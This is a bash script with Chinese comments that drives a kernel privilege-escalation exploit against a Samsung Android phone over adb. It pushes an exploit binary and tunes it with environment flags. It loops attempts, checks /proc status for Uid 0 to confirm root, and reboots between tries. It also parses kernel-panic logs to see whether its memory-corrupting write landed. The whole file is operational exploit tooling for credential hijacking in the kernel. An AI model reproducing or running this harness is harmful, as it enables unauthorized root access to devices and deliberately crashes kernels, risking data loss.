#!/bin/bash
# A611: 常驻刷 credhack 样本（task->cred = init_cred）
#   判据：/proc/<pid>/status 的 Uid 出现 0 0 0 0（走 real_cred）或 ev 出现 47530000
cd "$(dirname "$0")/../.." || exit 1
MAX=${1:-200}; DEV=192.168.31.142:5555
MINUP=${MINUP:-130}   # ★A611b: 三星经验——开机 <120s 时写窗口关闭(ret=0)，必须等够 boot quiet window
BIN=tmp/root/bin/glf.p129; EXP=bea0446daf1f6ccc93707620504b850c
LOG=tmp/root/credhack_attempts.log
BASE="$(grep -oP 'ENVS="\K[^"]+' tmp/root/stage7.sh | tr ' ' '\n' | grep -vE '^G12_(T2_DELAY|CREDHIJACK|OWNER_TASK|LM_WAITER)' | tr '\n' ' ')"
E="$BASE G12_T2_DELAY=500 G12_LAND_PROBE=1 G12_LEAK_IN_W=1 G12_TASK_FROM_CUR=1 G12_LM_WAITER=1 G12_MMAP_EV=1"
wait_dev() { local i U; for i in $(seq 1 60); do adb connect $DEV >/dev/null 2>&1
  U=$(timeout 6 adb -s $DEV shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r')
  [ -n "$U" ] && [ "$U" -gt ${MINUP:-130} ] 2>/dev/null && { echo "up=$U"; return 0; }; sleep 15; done; return 1; }
for A in $(seq 1 $MAX); do
  echo "===== credhack $A $(date +%H:%M:%S) MINUP=$MINUP =====" >> $LOG
  wait_dev || { echo "device-down" >> $LOG; sleep 30; continue; }
  M=$(timeout 20 adb -s $DEV shell "md5sum /data/local/tmp/glfZ 2>/dev/null"|cut -d' ' -f1|tr -d '\r')
  [ "$M" != "$EXP" ] && { timeout 90 adb -s $DEV push $BIN /data/local/tmp/glfZ >/dev/null 2>&1
    M=$(timeout 20 adb -s $DEV shell "md5sum /data/local/tmp/glfZ 2>/dev/null"|cut -d' ' -f1|tr -d '\r'); }
  echo "md5=$M" >> $LOG
  timeout 20 adb -s $DEV shell 'killall -9 glfZ 2>/dev/null; rm -f /data/local/tmp/gl_ev.bin /sdcard/gl_marks.txt' >/dev/null 2>&1
  timeout 25 adb -s $DEV shell "cd /data/local/tmp && $E nohup ./glfZ root >/dev/null 2>&1 &" >/dev/null 2>&1
  HIT=0
  for k in $(seq 1 12); do
    sleep 0.4
    P=$(timeout 6 adb -s $DEV shell 'pidof glfZ' 2>/dev/null|tr -d '\r'); [ -z "$P" ] && continue
    UU=$(timeout 6 adb -s $DEV shell "grep -E '^Uid' /proc/$P/status" 2>/dev/null|tr -d '\r')
    case "$UU" in *"0	0	0	0"*) echo "★★★ HIT $UU" | tee -a $LOG; HIT=1; break;; esac
  done
  echo "ev=$(timeout 8 adb -s $DEV shell 'od -A n -t x4 /data/local/tmp/gl_ev.bin 2>/dev/null|head -2|tr -s " "' 2>/dev/null|tr -d '\r'|tr '\n' ' ')" >> $LOG
  echo "mark=$(timeout 10 adb -s $DEV shell 'tail -3 /data/local/tmp/gl12.log 2>/dev/null' 2>/dev/null|tr -d '\r'|tr '\n' '|')" >> $LOG
  BAD=$(timeout 20 adb -s $DEV shell 'for p in /proc/[0-9]*; do c=$(cat $p/comm 2>/dev/null); case "$c" in ""|*[![:print:]]*) [ -n "$c" ] && echo "${p#/proc/} $(printf %s "$c" | od -An -tx1 | head -1)";; esac; done' 2>/dev/null|tr -d '\r'|head -3)
  [ -n "$BAD" ] && echo "★★★ GARBAGE-COMM: $BAD" | tee -a $LOG
  [ "$HIT" = "1" ] && { timeout 20 adb -s $DEV shell 'cat /proc/$(pidof glfZ)/status 2>/dev/null|head -8' > tmp/root/HIT_credhack.txt 2>&1; exit 0; }
  timeout 10 adb -s $DEV shell 'killall -9 glfZ 2>/dev/null' >/dev/null 2>&1
  # ★A623: 公开实现实测"连续 panic 后命中率显著下降(churn)"，一次开机只试一次；
  # 本轮结束后主动重启，拿一个干净 boot 再试。
  if ping -c1 -W2 192.168.31.142 >/dev/null 2>&1; then
    echo "reboot-for-clean-boot" >> $LOG
    timeout 20 adb -s $DEV reboot >/dev/null 2>&1
    sleep 20
  fi
  N=$(timeout 12 adb -s $DEV shell 'ls -t /data/log/dumpstate_lastkmsg_*_KP.log.gz 2>/dev/null|head -1'|tr -d '\r')
  [ -n "$N" ] && { timeout 120 adb -s $DEV pull "$N" tmp/root/kp/ >/dev/null 2>&1
    f=$(ls -t tmp/root/kp/*_KP.log.gz|head -1)
    python3 - "$f" >> $LOG <<'PY'
import sys,zipfile,re
z=zipfile.ZipFile(sys.argv[1]); t=max((z.read(x) for x in z.namelist()),key=len).decode('utf-8','replace')
t2=re.sub(r"<[0-9]+>\[\s*[\d.]+\]\s*","",t); t2=re.sub(r"\[\d+:\s*\S+:\d+\]","",t2)
m=re.search(r"virtual address ([0-9a-f]+)",t); fa=m.group(1) if m else "none"
i=t2.find("pc :")
print("KP %s fault=%s %s"%(sys.argv[1].split("/")[-1][:44],fa,t2[i:i+30].replace("\n"," ") if i>0 else ""))
wr=re.search(r"WnR = (\d)",t)
if "dead0000" in fa:
    print("\u2605\u2605\u2605 LANDED-fault-dead0000  \u2190 \u843d\u5730\u786e\u8ba4\uff08erase \u5df2\u6267\u884c\uff09")
else:
    print("not-landed (fault=%s WnR=%s)"%(fa, wr.group(1) if wr else "?"))
PY
  }
done
